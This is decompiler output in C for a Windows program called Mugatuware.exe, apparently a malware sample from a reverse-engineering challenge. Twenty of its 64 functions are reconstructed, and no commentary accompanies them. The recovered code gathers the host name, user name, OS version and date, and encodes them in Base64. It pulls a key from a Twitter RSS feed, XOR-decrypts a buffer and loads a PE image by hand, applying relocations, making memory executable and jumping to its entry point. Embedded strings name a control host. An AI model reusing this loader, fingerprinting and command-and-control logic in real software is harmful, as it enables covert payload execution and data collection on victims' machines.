#define _snprintf _snprintf_of_headers
#define memcpy_s memcpy_s_of_headers
#define strstr strstr_of_headers
#include <intrin.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdint.h>

#undef _snprintf
#undef memcpy_s
#undef strstr
#undef _freea
#define _freea _freea_of_program
#undef _msize
#define _msize _msize_of_program
#undef free
#define free free_of_program
#undef malloc
#define malloc malloc_of_program
typedef uint8_t _BYTE;
typedef uint16_t _WORD;
typedef uint32_t _DWORD;
typedef uint64_t _QWORD;
typedef uint64_t code(); // a function reached through an address: what it takes is not known

void *memcpy(void *, const void *, size_t);
void *memset(void *, int, size_t);
#ifndef CONCAT44
#define CONCAT44(high, low) ((uint64_t)((uint64_t)(high) << 32 | ((uint32_t)(low))))
#endif

// of other modules: what they take is not known, they are declared as what the calls read of them
__declspec(dllimport) int __stdcall CryptBinaryToStringA(int, int, int, int, int);
__declspec(dllimport) int __stdcall CryptStringToBinaryA(int, int, int, int, int, int, int);
__declspec(dllimport) int __stdcall DeleteDC(int);
uint64_t GetAdaptersInfo();
__declspec(dllimport) int __stdcall GetObjectW(int, int, int);
__declspec(dllimport) int __stdcall GetUserNameA(int, int);
__declspec(dllimport) int __stdcall SelectObject(int, int);
__declspec(dllimport) int __stdcall ShowWindow(int, int);
__declspec(dllimport) int __stdcall UpdateWindow(int);
__declspec(dllimport) int __stdcall WS2_32_115(int, int);
__declspec(dllimport) int __stdcall WS2_32_57(int, int);

// of the libraries linked into the program: known by their code, not written here
uint64_t _snprintf(), memcpy_s(), strstr();

// called, and not written here: they stop the program
uint64_t sub_40119d() { for (;;) __debugbreak(); }
uint64_t sub_401b77() { for (;;) __debugbreak(); }
uint64_t sub_401f9a() { for (;;) __debugbreak(); }

__int64 __cdecl sub_4013e1();
int __cdecl sub_4015e7();
int __cdecl sub_402124();
int __cdecl sub_40217f();
int __cdecl sub_4021ab();
int __cdecl sub_40237e();
int __cdecl sub_4023f9();
__int64 __cdecl sub_407158();
int __cdecl sub_401000();
int __cdecl sub_401325();
int __cdecl sub_401447();
int __cdecl sub_401491();
__int64 __cdecl sub_401531();
int __cdecl sub_40157d();
int __cdecl sub_40159f();
__int64 __cdecl sub_40166e();
int __cdecl sub_401769();
__int64 __cdecl sub_401827();
int __cdecl sub_401eb4();
__int64 __cdecl sub_40bfe4();

// variables of the program, as they are when it starts: their name says where they are
#pragma pack(push, 1)
struct data_4112c4 { // next to each other, as in the program
  unsigned __int8 byte_4112c4[4];
  unsigned __int8 byte_4112c8[32];
  unsigned __int8 byte_4112e8[8]; // its end is not proven
  unsigned __int8 byte_4112f0[8];
  unsigned __int8 byte_4112f8[12];
  unsigned __int8 byte_411304[12]; // its end is not proven
  unsigned __int8 byte_411310[348];
  unsigned __int8 byte_41146c[12];
  unsigned __int8 byte_411478[16];
  unsigned __int8 byte_411488[200]; // its end is not proven
};
extern struct data_4112c4 data_4112c4;
#define byte_4112c4 data_4112c4.byte_4112c4
#define byte_4112c8 data_4112c4.byte_4112c8
#define byte_4112e8 data_4112c4.byte_4112e8
#define byte_4112f0 data_4112c4.byte_4112f0
#define byte_4112f8 data_4112c4.byte_4112f8
#define byte_411304 data_4112c4.byte_411304
#define byte_411310 data_4112c4.byte_411310
#define byte_41146c data_4112c4.byte_41146c
#define byte_411478 data_4112c4.byte_411478
#define byte_411488 data_4112c4.byte_411488
struct data_41711c { // next to each other, as in the program
  unsigned __int8 byte_41711c[4]; // its end is not proven
  int dword_417120;
  int dword_417124;
  unsigned __int8 unnamed_417128[12];
  unsigned __int8 byte_417134[28]; // its end is not proven
  unsigned __int8 byte_417150[522];
  unsigned __int8 byte_41735a[261];
  unsigned __int8 byte_41745f[261];
  unsigned __int8 byte_417564[261];
  unsigned __int8 byte_417669[263]; // its end is not proven
  int dword_417770;
};
#define byte_41711c data_41711c.byte_41711c
#define dword_417120 data_41711c.dword_417120
#define dword_417124 data_41711c.dword_417124
#define byte_417134 data_41711c.byte_417134
#define byte_417150 data_41711c.byte_417150
#define byte_41735a data_41711c.byte_41735a
#define byte_41745f data_41711c.byte_41745f
#define byte_417564 data_41711c.byte_417564
#define byte_417669 data_41711c.byte_417669
#define dword_417770 data_41711c.dword_417770
int dword_411014 = 88498;
int dword_411028 = 88508;
int dword_411048 = 88108;
int dword_411054 = 88164;
int dword_411058 = 88192;
int dword_41105c = 88208;
int dword_411088 = 87978;
int dword_41108c = 87966;
int dword_4110ec = 87820;
int dword_411144 = 89444;
int dword_411158 = 88472;
int dword_411160 = 88328;
int dword_411164 = 88348;
int dword_41117c = 88396;
int dword_411180 = 88404;
int dword_411190 = 88458;
struct data_4112c4 data_4112c4 = {
  {0},
  {77, 0, 117, 0, 103, 0, 97, 0, 116, 0, 117, 0, 0, 0, 0, 0, 67, 114, 97, 122, 121, 80, 105, 108, 108, 115, 33, 33, 33},
  "<item>",
  "<title>",
  "</title>",
  "<pubDate>",
  {60, 47, 112, 117, 98, 68, 97, 116, 101, 62, 0, 0, 104, 116, 116, 112, 58, 47, 47, 116, 119, 105, 116, 114, 115, 115, 46, 109, 101, 47, 116, 
  119, 105, 116, 116, 101, 114, 95, 117, 115, 101, 114, 95, 116, 111, 95, 114, 115, 115, 47, 63, 117, 115, 101, 114, 61, 65, 67, 101, 110, 116, 
  101, 114, 70, 111, 114, 65, 110, 116, 115, 0, 0, 77, 111, 122, 105, 108, 108, 97, 47, 53, 46, 48, 32, 40, 87, 105, 110, 100, 111, 119, 115, 
  32, 78, 84, 32, 54, 46, 49, 59, 32, 87, 105, 110, 54, 52, 59, 32, 120, 54, 52, 59, 32, 114, 118, 58, 52, 55, 46, 48, 41, 32, 71, 101, 99, 
  107, 111, 47, 50, 48, 49, 48, 48, 49, 48, 49, 32, 70, 105, 114, 101, 102, 111, 120, 47, 52, 55, 46, 48, 0, 0, 0, 77, 0, 111, 0, 122, 0, 105, 
  0, 108, 0, 108, 0, 97, 0, 47, 0, 53, 0, 46, 0, 48, 0, 32, 0, 40, 0, 87, 0, 105, 0, 110, 0, 100, 0, 111, 0, 119, 0, 115, 0, 32, 0, 78, 0, 84, 
  0, 32, 0, 54, 0, 46, 0, 49, 0, 59, 0, 32, 0, 87, 0, 105, 0, 110, 0, 54, 0, 52, 0, 59, 0, 32, 0, 120, 0, 54, 0, 52, 0, 59, 0, 32, 0, 114, 0, 
  118, 0, 58, 0, 52, 0, 55, 0, 46, 0, 48, 0, 41, 0, 32, 0, 71, 0, 101, 0, 99, 0, 107, 0, 111, 0, 47, 0, 50, 0, 48, 0, 49, 0, 48, 0, 48, 0, 49, 
  0, 48, 0, 49, 0, 32, 0, 70, 0, 105, 0, 114, 0, 101, 0, 102, 0, 111, 0, 120, 0, 47, 0, 52, 0, 55, 0, 46, 0, 48, 0, 0, 0, 109, 0, 117, 0, 103, 
  0, 97, 0, 116, 0, 117, 0, 46, 0, 102, 0, 108, 0, 97, 0, 114, 0, 101, 0, 45, 0, 111, 0, 110, 0, 46, 0, 99, 0, 111, 0, 109},
  "%d-%d-%d",
  "%SYSTEMROOT%",
  {37, 48, 50, 100, 47, 37, 48, 50, 100, 47, 37, 100, 45, 37, 48, 50, 100, 58, 37, 48, 50, 100, 58, 37, 48, 50, 100, 0, 37, 115, 124, 37, 115, 
  124, 37, 115, 124, 37, 115, 124, 37, 115, 124, 37, 115, 0, 0, 0, 5, 0, 0, 192, 11, 0, 0, 0, 0, 0, 0, 0, 29, 0, 0, 192, 4, 0, 0, 0, 0, 0, 0, 
  0, 150, 0, 0, 192, 4, 0, 0, 0, 0, 0, 0, 0, 141, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 142, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 143, 0, 0, 192, 8, 
  0, 0, 0, 0, 0, 0, 0, 144, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 145, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 146, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 
  147, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 180, 2, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 181, 2, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 12, 0, 0, 0, 144},
};
int dword_416008 = (int)(void *)&byte_4112e8;
int dword_41600c = (int)(void *)&byte_4112f0;
int dword_416010 = (int)(void *)&byte_4112f8;
int dword_416014 = (int)(void *)&byte_411304;
int dword_416018 = (int)(void *)&byte_411310;
int dword_417114;
int dword_417118;
struct data_41711c data_41711c;
#pragma pack(pop)

// 0x10c3 not written: it calls a function that is not written: it jumps to an address that is computed

// 0x13de not written: it jumps to an address that is computed


__int64 __cdecl sub_4013e1(unsigned int a1, int a2, int a3)
{
  unsigned __int16 v1;
  int v2;
  int v3;
  int v4;
  unsigned int v5;

  v1 = *(_WORD *)(a2 + 6);
  v2 = a2 + *(_WORD *)(a2 + 20);
  for (v3 = 0; (unsigned __int16)v3 < v1; v3++) {
    v4 = (int)(unsigned __int16)v3 * 40;
    v5 = *(_DWORD *)(v4 + v2 + 36);
    if (a1 >= v5 && *(_DWORD *)(v4 + v2 + 32) + v5 > a1) {
      *(int *)a3 = (unsigned int)(unsigned __int16)v3 * 40 + v2 + 24;
      return CONCAT44((unsigned int)v3,(unsigned int)(a3 == 0));
    }
  }
  return CONCAT44((unsigned int)v3,(unsigned int)(a3 == 0));
}


int __cdecl sub_4015e7(int a1, unsigned int a2, int a3, int a4, int a5)
{
  int v1;
  int v2;
  int v3;
  unsigned __int8 v4;
  unsigned int v5;
  unsigned int v6;
  unsigned int v7;
  int v8;

  if (a3 != 0 && *(int *)a3 != 0) {
    // never ran
    v1 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int))dword_411088)(0, 0, 0,*(int *)a3);
    (*(unsigned __int64 (__fastcall *)(int, int, int))dword_41108c)(0, 0, v1);
    *(int *)a3 = 0;
  }
  v2 = sub_401f9a();
  if (v2 == 1) {
    return 1;
  }
  v3 = sub_401eb4(*(int *)a3, a4, a5);
  if (v3 == 1) {
    // never ran
    v4 = 1;
  }
  else {
    // never ran
    v5 = 0;
    while (v5 < a2) {
      v6 = *(_DWORD *)a4;
      v7 = v6;
      while (true) {
        if (*(_BYTE *)v7 == 0) {
          v8 = *(int *)a1 + (int)v5;
          *(_BYTE *)v8 ^= *(_BYTE *)(v5 % (v7 - v6) + *(int *)a4);
          v5++;
          break;
        }
        v7++;
      }
    }
    v4 = 0;
  }
  return v4;
}

// 0x188a not written: a function that opens the stack and does not come back after its call

// 0x198f not written: a call through an address, with a stack whose size is computed

// 0x1cda not written: a call through an address, with a stack whose size is computed

// 0x1f9a not written: a call through an address, with a stack whose size is computed

// 0x2093 not written: an address of the stack that was not seen as such: -8


int __cdecl sub_402124(void)
{
  typedef struct {
    unsigned __int16 f_0;
    unsigned __int8 unknown_2[12];
    unsigned __int16 f_e;
  } LocalFrame;
  LocalFrame frame;

  frame.f_0 = 0;
  *(int *)((int)&frame + 2) = 0;
  *(int *)((int)&frame + 6) = 0;
  *(int *)((int)&frame + 0xa) = 0;
  frame.f_e = 0;
  (*(unsigned __int64 (__fastcall *)(int, int, int))dword_411058)(0, 0,&frame);
  _snprintf(&byte_417669, 260,&byte_411488);
  return 0;
}


int __cdecl sub_40217f(void)
{
  int var_8;

  var_8 = 261;
  return GetUserNameA(&byte_41745f,&var_8) == 0;
}


int __cdecl sub_4021ab(void)
{
  int v1;
  int v2;
  int v3;
  unsigned int v4;
  unsigned __int16 var_298;
  _BYTE var_296 [398];
  unsigned __int8 var_108 [260];

  var_298 = 0;
  memset(var_296, 0, 398);
  var_108[0] = 0;
  memset((int)var_108 + 1, 0, 259);
  v1 = WS2_32_115(514,&var_298);
  if (v1 != 0) {
    return 1;
  }
  v2 = WS2_32_57(var_108, 260);
  if (v2 != -1) {
    for (v3 = (int)var_108; *(_BYTE *)v3 != 0; v3++) {
    }
    v4 = (unsigned int)v3 - (unsigned int)var_108;
    if (v4 <= 260) {
      memcpy(&byte_417150, var_108, v4);
    }
  }
  else {
    // never ran
    v1 = 1;
  }
  return v1;
}

// 0x225b not written: a call through an address, with a stack whose size is computed


int __cdecl sub_40237e(void)
{
  int v1;
  int var_118;
  int var_114 [68];

  memset(var_114, 0, 272);
  var_118 = 276;
  v1 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int))dword_41105c)(0, 0,&var_118);
  if (v1 == 0) {
    return 1;
  }
  _snprintf(&byte_41735a, 260,&byte_41146c);
  dword_417770 = var_114[0];
  return 0;
}


int __cdecl sub_4023f9(void)
{

  return (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int, int))dword_411054)(0, 0,&byte_411478,&byte_417564, 260) == 0;
}


__int64 __cdecl sub_407158(int a1)
{

  return (*(unsigned __int64 (__fastcall *)(int, int, int))dword_411144)(0, 0, a1);
}

// 0x1015e not written: it jumps to an address that is computed


int __cdecl sub_401000(int a1, int a2, int a3)
{
  int v1;
  int v2;
  int v3;
  unsigned __int16 v4;
  int v5;
  unsigned int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  int v12;

  memset(a2, 0,*(int *)(a1 + 84));
  v1 = *(int *)(a1 + 84);
  v2 = memcpy_s(a2, v1, a3, v1);
  if (v2 == 0) {
    // never ran
    v3 = *(int *)(a2 + 60);
    memset(a2, 0, v3 + 2);
    *(int *)(a2 + 60) = v3;
    v4 = *(_WORD *)(a1 + 20);
    v5 = v4 + a1;
    v6 = 0;
    while (true) {
      if (*(_WORD *)(a1 + 6) <= v6) {
        return 0;
      }
      v7 = v5 + (int)v6 * 40;
      v8 = v7 + 40;
      if (*(int *)v8 != 0) {
        v9 = *(int *)(v7 + 44);
        v10 = *(int *)(v7 + 36) + a2;
        memset(v10, 0,*(int *)(v7 + 32));
        v11 = *(int *)v8;
        v12 = memcpy_s(v10, v11, v9 + a3, v11);
        if (v12 != 0) {
          break;
        }
      }
      v6++;
    }
  }
  return 1;
}


int __cdecl sub_401325(int a1, int a2)
{
  int v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int v4;
  int v5;
  unsigned int v6;
  unsigned int v7;
  unsigned int v8;
  unsigned __int16 v9;
  unsigned __int16 v10;
  int v11;
  int v12;
  int v13;

  if (*(int *)(a1 + 52) == a2) {
    // never ran
    return 0;
  }
  if ((unsigned __int8)(*(_BYTE *)(a1 + 22) & 1) != 0) {
    // never ran
    return 1;
  }
  v1 = *(int *)(a1 + 160);
  v2 = *(_DWORD *)(a1 + 164);
  if (v1 != 0 && v2 != 0) {
    // never ran
    v3 = (unsigned int)a2 - *(_DWORD *)(a1 + 52);
    v4 = 0;
    for (v5 = v1 + a2; *(int *)v5 != 0 && v4 < v2; v5 += *(int *)(v5 + 4)) {
      v6 = *(_DWORD *)(v5 + 4);
      v7 = v6 - 8 >> 1;
      if (v7 != 0) {
        for (v8 = 0; v8 < v7; v8++) {
          v9 = *(_WORD *)(v5 + v8 * 2 + 8);
          v10 = (unsigned __int16)(v9 >> 12);
          v11 = (unsigned __int16)(v9 & 0xfff) + *(int *)v5 + a2;
          if (v10 == 1) {
            v12 = v3 >> 16;
          }
          else {
            if (v10 != 2) {
              if (v10 != 3 && v10 != 10) {
                goto LABEL_4013c1;
              }
              v13 = *(int *)v11 + (int)v3;
              *(int *)v11 = v13;
              goto LABEL_4013c1;
            }
            v12 = (unsigned __int16)v3;
          }
          *(int *)v11 += v12;
LABEL_4013c1:
          ;
        }
      }
      v4 += v6;
    }
  }
  return 0;
}


int __cdecl sub_401447(int a1, int a2, int a3)
{
  int v1;
  unsigned int v2;
  unsigned int v3;
  int v4;
  int v5;
  unsigned int v6;

  v1 = *(int *)(a1 + 60) + a1;
  v2 = *(_DWORD *)(v1 + 124);
  v3 = *(_DWORD *)(v1 + 120) + (unsigned int)a1;
  v4 = *(int *)(v3 + 36) + a2 * 2 + a1;
  v5 = *(int *)(v3 + 28) + (int)*(_WORD *)v4 * 4;
  v6 = *(_DWORD *)(v5 + a1) + (unsigned int)a1;
  *(_DWORD *)a3 = v6;
  if (v6 < v3 || v2 + v3 <= v6) {
    // never ran
    return 0;
  }
  return 1;
}


int __cdecl sub_401491(int a1, int a2, int a3)
{
  unsigned __int8 v1;
  int v2;
  __int64 v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int var_8;

  var_8 = 0;
  if (a1 == 0) {
    // never ran
    return 1;
  }
  if (a2 == 0) {
    // never ran
    v1 = 1;
  }
  else {
    // never ran
    v2 = *(int *)(a1 + 60) + a1;
    v3 = sub_401531(a1, v2);
    if ((int)v3 == 1) {
      v1 = 1;
    }
    else {
      v4 = sub_401000(v2, a2, a1);
      if (v4 == 1) {
        v1 = 1;
      }
      else {
        v5 = sub_40119d();
        if (v5 == 1) {
          v1 = 1;
        }
        else {
          v6 = sub_401325(v2, a2);
          if (v6 == 1) {
            v1 = 1;
          }
          else {
            v7 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int, int, int))dword_4110ec)(0, 0, a2, 0xaefc6, 64,&var_8);
            if (v7 == 0) {
              v1 = 1;
            }
            else {
              v8 = *(int *)(v2 + 40) + a2;
              if (v8 == 0) {
                v1 = 1;
              }
              else {
                v9 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int, int))v8)(0, 0, a2, 1, 0);
                if (v9 == 0) {
                  v1 = 1;
                }
                else {
                  *(int *)a3 = a2;
                  v1 = 0;
                }
              }
            }
          }
        }
      }
    }
  }
  return v1;
}


__int64 __cdecl sub_401531(int a1, int a2)
{
  int v1;
  unsigned __int8 v2;
  unsigned __int16 v3;

  if (*(_WORD *)a1 != 23117 || *(int *)a2 != 17744) {
    // never ran
    v1 = 23117;
    v2 = 1;
  }
  else {
    // never ran
    if (*(_WORD *)(a2 + 4) != 332) {
      v1 = 332;
      v2 = 1;
    }
    else if (*(_WORD *)(a2 + 24) != 267) {
      v1 = 267;
      v2 = 1;
    }
    else {
      v3 = *(_WORD *)(a2 + 22);
      if ((unsigned __int16)(v3 & 2) == 0) {
        v1 = 267;
        v2 = 1;
      }
      else {
        v1 = 8192;
        v2 = (unsigned __int16)(v3 & 0x2000) == 0;
      }
    }
  }
  return CONCAT44((unsigned int)v1,(unsigned int)v2);
}


int __cdecl sub_40157d(int a1, int a2, int a3, int a4)
{

  return -(unsigned int)(CryptStringToBinaryA(a1, a2, 1, a3, a4, 0, 0) != 0) + 1;
}


int __cdecl sub_40159f(int a1, int a2, int a3, int a4)
{

  return -(unsigned int)(CryptBinaryToStringA(a1, a2, 0x40000001, a3, a4) != 0) + 1;
}


__int64 __cdecl sub_40166e(void)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  int v12;

  v1 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int))dword_41117c)(0, 0, 0);
  v2 = dword_411028;
  v3 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int))v2)(0, 0, v1);
  v4 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int))v2)(0, 0, v1);
  v5 = dword_411048;
  v6 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int, int, int, int, int))v5)(0, 0, 0, 103, 0, 0, 0, 8192);
  v7 = dword_411158;
  v8 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int))v7)(0, 0, v6);
  dword_417114 = v8;
  v9 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int, int, int, int, int))v5)(0, 0, 0, 102, 0, 0, 0, 8192);
  v10 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int))v7)(0, 0, v9);
  dword_417118 = v10;
  v11 = SelectObject(v3, dword_417114);
  v12 = SelectObject(v4, dword_417118);
  GetObjectW(dword_417114, 24,&byte_41711c);
  (*(unsigned __int64 (__fastcall *)(int, int, int, int, int, int, int, int, int, int, int))dword_411014)(0, 0, v4, 0, 0, dword_417120, dword_417124, v3, 0, 0, 0x660046);
  GetObjectW(dword_417118, 24,&byte_417134);
  SelectObject(v3, v11);
  SelectObject(v4, v12);
  DeleteDC(v3);
  DeleteDC(v4);
  return (*(unsigned __int64 (__fastcall *)(int, int, int, int))dword_411180)(0, 0, 0, v1);
}


int __cdecl sub_401769(int a1)
{
  int v1;

  v1 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int, int, int, int, int, int, int, int, int, int, int))dword_411164)(0, 0, 0,&byte_4112c8,&byte_4112c4, 0xcf0000,-0x80000000, 0, 516, 352, 0, 0, a1, 0);
  if (v1 == 0) {
    // never ran
    return v1;
  }
  ShowWindow(v1, 3);
  UpdateWindow(v1);
  return 1;
}


__int64 __cdecl sub_401827(unsigned int a1)
{
  typedef struct {
    int f_0;
    int f_4;
    int f_8;
    int f_c;
    int f_10;
    __int64 f_14;
    int f_1c;
    int f_20;
    int f_24;
    int f_28;
    int f_2c;
  } LocalFrame;
  int v1;
  LocalFrame frame;

  frame.f_0 = 48;
  frame.f_4 = 3;
  frame.f_8 = (int)sub_401b77;
  frame.f_c = 0;
  frame.f_10 = 0;
  frame.f_14 = a1;
  v1 = (int)(*(unsigned __int64 (__fastcall *)(int, int, int, int))dword_411190)(0, 0, 0, 0x7f00);
  frame.f_1c = v1;
  frame.f_20 = 6;
  frame.f_24 = (int)&byte_4112c4;
  frame.f_28 = (int)&byte_4112c8;
  frame.f_2c = 0;
  return (*(unsigned __int64 (__fastcall *)(int, int, int))dword_411160)(0, 0,&frame);
}


int __cdecl sub_401eb4(int a1, int a2, int a3)
{
  unsigned __int8 v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;

  if (a2 == 0) {
    // never ran
    return 1;
  }
  if (a3 == 0) {
    // never ran
    v1 = 1;
  }
  else {
    // never ran
    v2 = strstr(a1, dword_416008);
    if (v2 != 0) {
      v3 = strstr(v2, dword_41600c);
      if (v3 != 0) {
        v4 = strstr(v3, dword_416010);
        if (v4 != 0) {
          v5 = dword_41600c;
          for (v6 = v5; *(_BYTE *)v6 != 0; v6++) {
          }
          *(int *)a2 = v3 + (v6 - v5);
          *(_BYTE *)v4 = 0;
          v7 = strstr(v4 + 1, dword_416014);
          if (v7 != 0) {
            v8 = strstr(v7, dword_416018);
            if (v8 != 0) {
              v9 = dword_416014;
              for (v10 = v9; *(_BYTE *)v10 != 0; v10++) {
              }
              v11 = v7 + (v10 - v9);
              *(int *)a3 = v11;
              *(_BYTE *)v8 = 0;
            }
          }
        }
      }
    }
    if (*(int *)a2 == 0) {
      v1 = 1;
    }
    else {
      v1 = *(int *)a3 == 0;
    }
  }
  return v1;
}


__int64 __cdecl sub_40bfe4(int a1)
{

  return (*(code *)a1)();
}

// machine code of Mugatuware.exe, besides 156 functions of libraries: 20 written of 64
//   not written: sub_10c3: it calls a function that is not written: it jumps to an address that is computed
//   not written: sub_13de: it jumps to an address that is computed
//   not written: sub_188a: a function that opens the stack and does not come back after its call
//   not written: sub_198f: a call through an address, with a stack whose size is computed
//   not written: sub_1cda (WinMain): a call through an address, with a stack whose size is computed
//   not written: sub_1f9a: a call through an address, with a stack whose size is computed
//   not written: sub_2093: an address of the stack that was not seen as such: -8
//   not written: sub_225b: a call through an address, with a stack whose size is computed
//   not written: sub_10158 (GetAdaptersInfo): only jumps to the import GetAdaptersInfo
//   not written: sub_1015e: it jumps to an address that is computed
//   not written: code at +0x4bc7 to +0x4c5c: it ran, and no function that is listed here reaches it
//   not written: code at +0x4c9f to +0x4ce0: it ran, and no function that is listed here reaches it
//   not written: code at +0x4ce2 to +0x4d40: it ran, and no function that is listed here reaches it
//   not written: code at +0x5fa9 to +0x5fb7: it ran, and no function that is listed here reaches it
//   not written: code at +0x76c4 to +0x772b: it ran, and no function that is listed here reaches it
//   not written: code at +0x774b to +0x7750: it ran, and no function that is listed here reaches it
//   not written: code at +0x777f to +0x7799: it ran, and no function that is listed here reaches it
//   not written: code at +0x78bc to +0x78da: it ran, and no function that is listed here reaches it
//   not written: code at +0x7912 to +0x7944: it ran, and no function that is listed here reaches it
//   not written: code at +0x79df to +0x79ef: it ran, and no function that is listed here reaches it
//   not written: code at +0x79f1 to +0x7a08: it ran, and no function that is listed here reaches it
//   not written: code at +0x7b0b to +0x7b14: it ran, and no function that is listed here reaches it
//   not written: code at +0x7b95 to +0x7bbc: it ran, and no function that is listed here reaches it
//   not written: code at +0x7cf7 to +0x7d00: it ran, and no function that is listed here reaches it
//   not written: code at +0x7d4a to +0x7d5a: it ran, and no function that is listed here reaches it
//   not written: code at +0x7d6b to +0x7d7a: it ran, and no function that is listed here reaches it
//   not written: code at +0x7d7f to +0x7d8e: it ran, and no function that is listed here reaches it
//   not written: code at +0x7da0 to +0x7db9: it ran, and no function that is listed here reaches it
//   not written: code at +0x7dcd to +0x7dd3: it ran, and no function that is listed here reaches it
//   not written: code at +0x7dd9 to +0x7e15: it ran, and no function that is listed here reaches it
//   not written: code at +0x7e1b to +0x7e46: it ran, and no function that is listed here reaches it
//   not written: code at +0x7e5b to +0x7e5f: it ran, and no function that is listed here reaches it
//   not written: code at +0x7e65 to +0x7e96: it ran, and no function that is listed here reaches it
//   not written: code at +0x7e9f to +0x7ea4: it ran, and no function that is listed here reaches it
//   not written: code at +0x7ead to +0x7eb2: it ran, and no function that is listed here reaches it
//   not written: code at +0x7ec3 to +0x7f4e: it ran, and no function that is listed here reaches it
//   not written: code at +0x7fcb to +0x7ff7: it ran, and no function that is listed here reaches it
//   not written: code at +0x8015 to +0x801f: it ran, and no function that is listed here reaches it
//   not written: code at +0x802e to +0x8034: it ran, and no function that is listed here reaches it
//   not written: code at +0x81ae to +0x81c2: it ran, and no function that is listed here reaches it
//   not written: code at +0x81c8 to +0x81e0: it ran, and no function that is listed here reaches it
//   not written: code at +0x81fe to +0x8221: it ran, and no function that is listed here reaches it
//   not written: code at +0xa151 to +0xa174: it ran, and no function that is listed here reaches it
//   not written: code at +0xa179 to +0xa180: it ran, and no function that is listed here reaches it
// other modules where code ran: 0 written of 46
//   not written: 46 modules of Windows: they are not the program: not read
